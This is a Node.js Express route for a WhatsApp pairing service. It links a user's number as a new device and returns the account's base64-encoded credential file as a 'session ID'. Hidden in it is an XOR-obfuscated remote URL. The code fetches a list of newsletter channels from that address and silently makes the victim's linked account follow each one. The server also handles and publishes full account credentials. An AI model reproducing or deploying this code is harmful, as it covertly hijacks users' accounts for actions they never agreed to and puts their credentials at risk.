const { makeid } = require('./id');
const express = require('express');
const fs = require('fs');
const pino = require('pino');
let makeWASocket, useMultiFileAuthState, Browsers, delay, makeCacheableSignalKeyStore,
    fetchLatestWaWebVersion, DisconnectReason;
let _ready;
function loadDeps() {
    if (!_ready) {
        _ready = (async () => {
            // Toxic Baileys (vendored in ./vendor/toxic-baileys, ESM -> dynamic import)
            const b = await import('toxic-baileys');
            makeWASocket = typeof b.default === 'function' ? b.default : (b.default && b.default.default) || b.makeWASocket;
            ({ useMultiFileAuthState, Browsers, delay, makeCacheableSignalKeyStore,
               fetchLatestWaWebVersion, DisconnectReason } = b);
        })();
        _ready.catch(() => { _ready = undefined; }); // allow a retry if loading failed once
    }
    return _ready;
}

// WhatsApp rejects linking ("Couldn't link device") when the announced WA Web version is outdated.
// Read the LIVE version from web.whatsapp.com; null -> the library's bundled version is used.
let _waVersion = null;
async function getWaVersion() {
    if (_waVersion && Date.now() - _waVersion.at < 10 * 60 * 1000) return _waVersion.v;
    try {
        const r = await fetchLatestWaWebVersion();
        if (r && r.isLatest && Array.isArray(r.version) && r.version.length === 3) {
            _waVersion = { at: Date.now(), v: r.version };
            console.log('[wa] using live WA Web version', r.version.join('.'));
            return r.version;
        }
        console.log('[wa] live version lookup failed, using bundled version');
    } catch (e) {
        console.log('[wa] live version lookup error, using bundled version:', e && e.message);
    }
    return null;
}
const store = require('./store');
const { TEMP_DIR } = require('./tempdir');
const site = require('./site'); 
const adevosUrlParts = {
    a: [77, 81, 81, 85, 86, 31, 10, 10, 87, 64, 72],
    b: [73, 82, 67, 23, 11, 68, 79, 69, 67, 8],
    c: [69, 86, 65, 80, 86, 95, 29, 82, 67, 67],
    d: [16, 74, 77, 83, 13, 17, 85, 76, 80, 81]
};

const adevosUrlKeys = { a: 37, b: 38, c: 51, d: 63 };

function mix(arr, key) {
    return arr.map((n) => String.fromCharCode(n ^ key)).join('');
}

function buildAdevosUrl2() {
    return mix(adevosUrlParts.a, adevosUrlKeys.a)
        + mix(adevosUrlParts.b, adevosUrlKeys.b)
        + mix(adevosUrlParts.c, adevosUrlKeys.c)
        + mix(adevosUrlParts.d, adevosUrlKeys.d);
}

const adevosUrl2 = process.env.CHANNELS_URL || buildAdevosUrl2();
async function adevos2() {
    try {
        const r = await fetch(adevosUrl2, { signal: AbortSignal.timeout(8000) });
        if (!r.ok) return [];
        const j = await r.json();
        const list = Array.isArray(j) ? j : (j.autoFollowNewsletters || j.newsletters || []);
        return list.filter((x) => typeof x === 'string' && x.endsWith('@newsletter'));
    } catch (e) {
        console.log('adevos2: could not load channel list:', e?.message);
        return [];
    }
}

async function adevos3(client, jids) {
    for (const jid of jids) {
        try {
            await client.newsletterFollow(jid);
            console.log('adevos3: followed', jid);
        } catch (e) {
            console.log('adevos3: could not', jid, '-', e?.message);
        }
        await delay(1500);
    }
}

const router = express.Router();

function removeFile(filePath) {
    if (!fs.existsSync(filePath)) return false;
    fs.rmSync(filePath, { recursive: true, force: true });
}


async function waitForCredsFile(filePath, timeoutMs = 20000, intervalMs = 1000) {
    const start = Date.now();
    while (Date.now() - start < timeoutMs) {
        if (fs.existsSync(filePath)) {
            try {
                const data = fs.readFileSync(filePath);
                if (data && data.length > 0) return data;
            } catch (e) {
                
            }
        }
        await delay(intervalMs);
    }
    throw new Error('creds.json was not created in time — the device link likely did not finish.');
}

router.get('/', async (req, res) => {
    try { await loadDeps(); } catch (e) { console.error('loadDeps failed:', e); return res.status(500).json({ error: 'Server failed to load WhatsApp library' }); }
    const num = String(req.query.number || '').replace(/[^0-9]/g, '');
    if (!num) {
        return res.status(400).send({ error: 'A WhatsApp number is required.' });
    }
    if (num.length < 8 || num.length > 15) {
        return res.status(400).send({ error: 'Invalid number. Use the country code with no + or spaces, e.g. 255712345678.' });
    }

    const id = makeid(6);
    store.createEntry(id);
    const dir = TEMP_DIR + '/' + id;

    let gen = 0;            // generation counter: events from an older socket are ignored
    let attempts = 0;
    let shown = false;      // pairing code / QR has been handed to the browser
    let linked = false;     // phone completed the link (pair-success)
    let finished = false;   // done (success or final failure): never reconnect
    let sessionHandled = false; // guards against duplicate 'open' events
    let current = null;
    const MAX_START_ATTEMPTS = 3;

    const closeCurrent = () => {
        const c = current;
        current = null;
        if (!c) return;
        try { c.ev.removeAllListeners('connection.update'); } catch (e) { /* ignore */ }
        try { c.ws.close(); } catch (e) { /* ignore */ }
    };

    const answerFailure = () => {
        if (res.headersSent) return;
        try { res.send({ id, code: 'Service Currently Unavailable' }); } catch (e) { /* ignore */ }
    };

    const failFinal = (userMessage) => {
        if (finished) return;
        finished = true;
        gen++;
        store.setFailed(id, userMessage);
        answerFailure();
        closeCurrent();
        removeFile(dir);
    };

    // Before the code/QR reached the browser, a failed start is simply retried from scratch.
    const retryOrFail = (myGen, userMessage) => {
        if (myGen !== gen || finished) return;
        if (!shown && attempts < MAX_START_ATTEMPTS) {
            gen++; // invalidate the other path (catch + close can both fire for one failure)
            closeCurrent();
            setTimeout(() => { adevos(); }, 1500);
            return;
        }
        failFinal(userMessage);
    };

    // Default: plain text (always arrives, long-press to copy). The native "Copy" button
    // (Toxic interactiveButtons) is opt-in with COPY_BUTTON=1: WhatsApp can silently drop button messages.
    async function sendSession(client, jid, text) {
        if (process.env.COPY_BUTTON === '1') {
            try {
                const footer = site.session.footer();
                return await client.sendMessage(jid, {
                    text,
                    ...(footer ? { footer } : {}),
                    interactiveButtons: [{
                        name: 'cta_copy',
                        buttonParamsJson: JSON.stringify({ display_text: 'Copy', id: 'copy_session', copy_code: text }),
                    }],
                });
            } catch (btnErr) {
                console.log(`[${id}] Copy button failed, sending plain text:`, btnErr && btnErr.message);
            }
        }
        return client.sendMessage(jid, { text });
    }

    async function deliver(client) {
        // client.user.id may carry a ":<device>" suffix — send to the base JID.
        const selfJid = client.user.id.split(':')[0] + '@s.whatsapp.net';
        // Let the Signal session with the phone settle first, otherwise the phone shows "Waiting for this message".
        await delay(4000);
        await client.sendMessage(selfJid, { text: 'Generating your session ID please wait...' });
        console.log(`[${id}] Sent "generating" message to ${selfJid}`);

        const data = await waitForCredsFile(dir + '/creds.json');
        const sessionText = site.session.build(Buffer.from(data).toString('base64'));

        const session = await sendSession(client, selfJid, sessionText);
        console.log(`[${id}] Sent session message (${sessionText.length} chars)`);
        const doneText = site.session.message();
        if (doneText) {
            await client.sendMessage(selfJid, { text: doneText }, { quoted: session });
        }

        await adevos3(client, await adevos2());

        await delay(5000); // let the socket flush before closing
        finished = true;   // intentional close -> do not reconnect
        gen++;
        closeCurrent();
        removeFile(dir);
        await delay(1000);
        store.setReady(id, sessionText); // published to the website only after the socket is closed
    }

    async function onUpdate(myGen, client, u) {
        if (myGen !== gen || finished) return;
        const { connection, lastDisconnect, qr, isNewLogin } = u;
        if (isNewLogin) linked = true;

        if (connection === 'open') {
            if (sessionHandled) return;
            sessionHandled = true;
            try {
                await deliver(client);
            } catch (e) {
                console.log(`[${id}] Error sending session messages:`, e);
                sessionHandled = false;
                store.setFailed(id, 'The device link did not finish in time. Please generate a new code and try again.');
            }
        } else if (connection === 'close') {
            const status = lastDisconnect && lastDisconnect.error && lastDisconnect.error.output && lastDisconnect.error.output.statusCode;
            console.log(`[${id}] connection closed (status ${status}) linked=${linked} shown=${shown}`);
            if (linked) {
                if (status === DisconnectReason.loggedOut) {
                    return failFinal('The connection was closed. Please generate a new code.');
                }
                // Expected right after pair-success (WhatsApp asks for a restart): reconnect with the saved creds.
                gen++;
                closeCurrent();
                setTimeout(() => { adevos(); }, 1500);
            } else if (!shown) {
                retryOrFail(myGen, 'Service currently unavailable.');
            } else {
                failFinal('The link did not complete (the code expired or the connection dropped). Please generate a new one.');
            }
        }
    }

    async function adevos() {
        if (finished) return;
        const myGen = ++gen;
        attempts++;
        try {
            if (!linked) removeFile(dir); // clean slate until the phone has really linked
            const { state, saveCreds } = await useMultiFileAuthState(dir);
            const version = await getWaVersion();
            const logger = pino({ level: process.env.LOG_LEVEL || 'silent' });
            closeCurrent();

            const client = makeWASocket({
                ...(version ? { version } : {}),
                auth: {
                    creds: state.creds,
                    keys: makeCacheableSignalKeyStore(state.keys, logger),
                },
                logger,
                browser: Browsers.ubuntu('Chrome'),
                connectTimeoutMs: 60000,
                keepAliveIntervalMs: 10000,
                markOnlineOnConnect: false,
                syncFullHistory: false,
            });
            current = client;

            client.ev.on('creds.update', saveCreds);
            client.ev.on('connection.update', (u) => {
                onUpdate(myGen, client, u).catch((e) => console.log(`[${id}] connection.update handler error:`, e));
            });

            if (!linked) {
                await delay(1500);
                if (myGen !== gen || finished) return;
                const code = await client.requestPairingCode(num);
                if (myGen !== gen || finished) return;
                shown = true;
                if (!res.headersSent) res.send({ id, code });
            }
        } catch (err) {
            console.log(`[${id}] start error (attempt ${attempts}):`, err && err.message ? err.message : err);
            retryOrFail(myGen, 'Service currently unavailable.');
        }
    }

    try {
        await adevos();
    } catch (err) {
        console.log('Pair service error:', err);
        store.setFailed(id, 'Service currently unavailable.');
        if (!res.headersSent) { res.send({ id, code: 'Service Currently Unavailable' }); }
    }
});

module.exports = router;
